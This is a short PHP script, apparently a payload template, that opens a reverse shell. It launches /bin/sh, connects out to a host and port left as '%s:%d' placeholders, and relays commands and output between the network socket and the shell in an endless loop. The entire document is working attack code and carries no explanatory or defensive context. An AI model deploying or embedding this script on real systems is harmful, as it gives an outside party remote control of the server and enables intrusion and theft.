<?php
$prog = "/bin/sh";
$stream = stream_socket_client("tcp://%s:%d", $errno, $errstr, 30);
$process = proc_open($prog, array(0=>array("pipe", "r"), 1=>array("pipe", "w"), 2=>array("pipe", "w")), $pipes);
stream_set_blocking($stream, 0);
while (true) {
	$readArray = array($stream, $pipes[1]);
	$empty = null;
	stream_select($readArray, $empty, $empty, null);
	if (in_array($stream, $readArray)) {
		fwrite($pipes[0], fread($stream, 1024));
	}
	if (in_array($pipes[1], $readArray)) {
		fwrite($stream, fread($pipes[1], 1024));
	}
}
?>
